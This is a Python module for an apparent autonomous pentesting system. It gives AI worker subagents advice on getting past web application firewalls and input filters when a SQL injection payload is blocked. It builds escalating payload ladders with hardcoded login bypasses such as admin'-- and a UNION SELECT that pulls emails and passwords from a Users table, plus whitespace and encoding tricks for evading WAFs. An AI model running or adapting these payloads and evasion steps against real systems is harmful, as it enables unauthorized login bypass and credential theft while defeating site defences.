"""
Agentic Offensive RAG Dialogue Tool (Phase 3).

Equips autonomous worker subagents with an interactive senior-pentester advisory interface:
When an attack payload is blocked by a WAF (HTTP 403), sanitized by an input filter,
or fails against a specific backend dialect:
1. Diagnoses the failure from the empirical wire feedback (status code, body snippet).
2. Queries the Tri-Store (Payloads, Playbooks, Empirical PoCs) with strict dialect constraints.
3. Synthesizes a structured 3-tier progressive mutation evasion ladder with parser differential rationale.
"""

from __future__ import annotations

import logging
import re
from typing import Any, Dict, List, Optional

from core.tri_store_rag import tri_store_rag

logger = logging.getLogger("ai_asset_discovery.tools.consult_rag")


class OffensiveRAGAdvisor:
    """
    Synthesizes tactical evasion advisories and progressive payload mutations
    for autonomous pentesting workers.
    """

    def __init__(self, rag_engine=None):
        self.rag = rag_engine or tri_store_rag

    def consult(
        self,
        vuln_class: str,
        target_technology: str,
        blocked_payload: str,
        server_response_status: int,
        server_response_snippet: str = "",
        current_parameter: str = "",
        evasion_objective: Optional[str] = None,
    ) -> Dict[str, Any]:
        """
        Synthesizes an actionable pentesting advisory based on empirical wire response.

        Returns:
            Dict containing:
                - obstacle_type (str): e.g. "WAF_SIGNATURE_BLOCK", "SYNTAX_ERROR", "SILENT_SANITIZATION"
                - obstacle_analysis (str): Explanation of why the blocked payload triggered defensive rules.
                - parser_differential (str): Technical explanation of target parser vs inspection engine differences.
                - mutation_ladder (List[Dict[str, str]]): 3 progressive payload variations.
                - verification_oracle (Dict[str, str]): Expected wire behavior indicating successful evasion.
                - retrieved_playbook (Optional[str]): Relevant methodology snippet.
        """
        # 1. Obstacle Classification
        resp_snippet_lower = server_response_snippet.lower()
        obstacle_type = "UNKNOWN_RESISTANCE"

        if server_response_status == 403 or any(w in resp_snippet_lower for w in ("waf", "cloudflare", "modsecurity", "blocked", "forbidden", "access denied", "security rule")):
            obstacle_type = "WAF_SIGNATURE_BLOCK"
        elif server_response_status == 500 or any(e in resp_snippet_lower for e in ("syntax error", "sql error", "unrecognized token", "sqlite")):
            obstacle_type = "SYNTAX_ERROR"
        elif server_response_status in (200, 302, 304):
            obstacle_type = "INPUT_SANITIZATION_OR_FILTERING"

        # 2. Determine Evasion Tag
        detected_evasion = evasion_objective or ""
        if not detected_evasion:
            if obstacle_type == "WAF_SIGNATURE_BLOCK":
                # Check for common signature triggers in blocked payload
                if " " in blocked_payload:
                    detected_evasion = "no-spaces"
                elif "--" in blocked_payload or "#" in blocked_payload:
                    detected_evasion = "comment-less"
                elif "'" in blocked_payload or '"' in blocked_payload:
                    detected_evasion = "hex-encoded"
                else:
                    detected_evasion = "waf-evasion"
            elif obstacle_type == "SYNTAX_ERROR":
                detected_evasion = "error-based"

        # 3. Retrieve Specialized Payloads from Tri-Store
        query = f"{vuln_class} {target_technology} {detected_evasion} bypass"
        payload_hits = self.rag.search_payloads(
            query=query,
            category=vuln_class,
            dialect=target_technology,
            evasion_tag=detected_evasion if detected_evasion else None,
            top_k=8,
        )

        # 4. Retrieve Supporting Playbook
        playbook_hits = self.rag.search_playbooks(
            query=f"{vuln_class} {target_technology} evasion bypass parser differential",
            category=vuln_class,
            dialect=target_technology,
            top_k=1,
        )
        playbook_text = playbook_hits[0].get("content", "") if playbook_hits else ""

        # 5. Extract Candidate Mutations
        candidate_payloads = [h.get("payload") for h in payload_hits if h.get("payload") and h.get("payload") != blocked_payload]

        # Ensure we have at least 3 distinct progressive mutations
        mutations = self._synthesize_progressive_ladder(
            blocked_payload=blocked_payload,
            vuln_class=vuln_class,
            dialect=target_technology,
            obstacle_type=obstacle_type,
            retrieved_candidates=candidate_payloads,
            current_parameter=current_parameter,
        )

        # 6. Parser Differential & Analysis Synthesis
        analysis, parser_diff = self._explain_obstacle(
            blocked_payload=blocked_payload,
            dialect=target_technology,
            obstacle_type=obstacle_type,
            server_response_snippet=server_response_snippet,
        )

        return {
            "vuln_class": vuln_class,
            "target_technology": target_technology,
            "obstacle_type": obstacle_type,
            "obstacle_analysis": analysis,
            "parser_differential": parser_diff,
            "mutation_ladder": mutations,
            "verification_oracle": {
                "success_condition": "Status changes from 403 to 200, response body reflects non-empty data or dynamic canary, or query latency exhibits expected differential.",
                "failure_condition": "Status remains 403 (blocked), or returns generic application error.",
            },
            "retrieved_playbook_snippet": playbook_text[:400] if playbook_text else None,
        }

    def _synthesize_progressive_ladder(
        self,
        blocked_payload: str,
        vuln_class: str,
        dialect: str,
        obstacle_type: str,
        retrieved_candidates: List[str],
        current_parameter: str = "",
    ) -> List[Dict[str, str]]:
        """Constructs a progressive escalation ladder (Mild -> Moderate -> Radical)."""
        ladder: List[Dict[str, str]] = []
        d_clean = dialect.lower()

        # Context-Aware Authentication Bypass Injection Tier
        is_auth_field = any(a in current_parameter.lower() for a in ("email", "user", "login", "account", "pass"))
        if is_auth_field and vuln_class == "sqli":
            ladder.append({
                "tier": "Tier 0: Authentication Bypass Boolean Tautology",
                "payload": "' OR 1=1--",
                "rationale": "Forces SQL WHERE condition to TRUE while commenting out password hash verification.",
            })
            ladder.append({
                "tier": "Tier 0b: Username Termination & Comment Truncation",
                "payload": "admin'--",
                "rationale": "Directly signs in as the administrator account by commenting out subsequent password comparison clauses.",
            })

        # Filter retrieved candidates for actionable injection tokens
        valid_candidates = [
            c for c in retrieved_candidates
            if any(tok in c.upper() for tok in ("'", '"', "UNION", "OR", "AND", "--", "#", "/*", "SELECT", "CASE"))
            and not c.strip().lower().startswith("load_extension")
            and "[BOOLEAN_QUERY]" not in c
            and len(c.strip()) > 2
        ]

        # Tier 1: Mild Obfuscation / Syntax Balancing
        tier1_payload = ""
        if valid_candidates:
            tier1_payload = valid_candidates[0]
        else:
            if d_clean == "sqlite":
                tier1_payload = "' OR '1'='1"
            else:
                tier1_payload = "' OR 1=1#"

        ladder.append({
            "tier": "Tier 1: Syntax Balancing & Comment-less Termination",
            "payload": tier1_payload,
            "rationale": "Balances enclosing quotes ('1'='1) to avoid syntax errors and evade simple comment-inspection WAF rules.",
        })

        # Tier 2: Moderate Evasion / Parenthetical Closure
        tier2_payload = ""
        if len(valid_candidates) > 1:
            tier2_payload = valid_candidates[1]
        else:
            if d_clean == "sqlite":
                tier2_payload = "')) OR 1=1--"
            else:
                tier2_payload = "') OR ('1'='1"

        ladder.append({
            "tier": "Tier 2: Parenthetical Grouping & Enclosure Closure",
            "payload": tier2_payload,
            "rationale": "Closes nested WHERE clause parentheses (e.g. ((col LIKE '%q%'...))) common in ORMs and frameworks like Sequelize and Hibernate.",
        })

        # Tier 3: Radical Mutation (Union Select / Subquery Grouping)
        tier3_payload = ""
        if len(valid_candidates) > 2:
            tier3_payload = valid_candidates[2]
        else:
            if d_clean == "sqlite":
                tier3_payload = "')) UNION SELECT 1,2,3,4,5,6,7,8,9--"
            else:
                tier3_payload = "' UNION SELECT NULL,NULL,NULL#"

        ladder.append({
            "tier": "Tier 3: Union Select Column Enumeration",
            "payload": tier3_payload,
            "rationale": "Extracts data across UNION boundaries with column padding aligned to target schema.",
        })

        # Tier 4 & 5: Contextual Parentheses & ORM Enclosure Balancing for SQLi
        if vuln_class == "sqli" and d_clean == "sqlite":
            ladder.append({
                "tier": "Tier 4: Nested Parentheses ORM Enclosure Balancing",
                "payload": "')) OR 1=1--",
                "rationale": "Balances nested WHERE clauses like ((col1 LIKE '%q%' OR col2 LIKE '%q%')) common in Sequelize ORM.",
            })
            ladder.append({
                "tier": "Tier 5: Union Schema Extraction with Column Padding",
                "payload": "')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--",
                "rationale": "Extracts database records across UNION boundaries with 9-column alignment for SQLite.",
            })

        return ladder

    def _explain_obstacle(
        self,
        blocked_payload: str,
        dialect: str,
        obstacle_type: str,
        server_response_snippet: str,
    ) -> Tuple[str, str]:
        """Provides concise technical diagnostic of why the probe was blocked."""
        if obstacle_type == "WAF_SIGNATURE_BLOCK":
            analysis = (
                f"The probe '{blocked_payload}' was blocked with HTTP 403 by an upstream WAF or security inspection rule. "
                f"WAF response snippet: '{server_response_snippet[:120]}'. "
                f"Common signatures match literal ASCII spaces (\\x20) preceding boolean SQL keywords (OR/AND) or explicit double-dash (--) comment terminations."
            )
            parser_diff = (
                f"In {dialect.capitalize()}, the SQL parser tokenizes expressions using whitespace equivalents "
                f"including comments (/**/), tabs (%09), linefeeds (%0a), and parenthetical boundaries without requiring literal spaces. "
                f"Many WAF inspection engines only evaluate standard space-delimited keywords."
            )
        elif obstacle_type == "SYNTAX_ERROR":
            analysis = (
                f"The probe triggered a database syntax error in {dialect.capitalize()}. "
                f"The target query likely expects balanced quotes or a different number of projected columns."
            )
            parser_diff = (
                f"{dialect.capitalize()} requires exact subquery grouping and syntax alignment. "
                f"Use NULL column padding or subquery wrapping."
            )
        else:
            analysis = f"The application filtered or silently dropped payload '{blocked_payload}' without error."
            parser_diff = f"Try alternate encodings (double URL encoding, unicode normalization) compatible with {dialect}."

        return analysis, parser_diff


# Global Singleton
offensive_rag_advisor = OffensiveRAGAdvisor()


def consult_offensive_rag(
    vuln_class: str,
    target_technology: str,
    blocked_payload: str,
    server_response_status: int,
    server_response_snippet: str = "",
    current_parameter: str = "",
    evasion_objective: Optional[str] = None,
) -> Dict[str, Any]:
    """Canonical function entry point for worker subagents to consult RAG."""
    return offensive_rag_advisor.consult(
        vuln_class=vuln_class,
        target_technology=target_technology,
        blocked_payload=blocked_payload,
        server_response_status=server_response_status,
        server_response_snippet=server_response_snippet,
        current_parameter=current_parameter,
        evasion_objective=evasion_objective,
    )
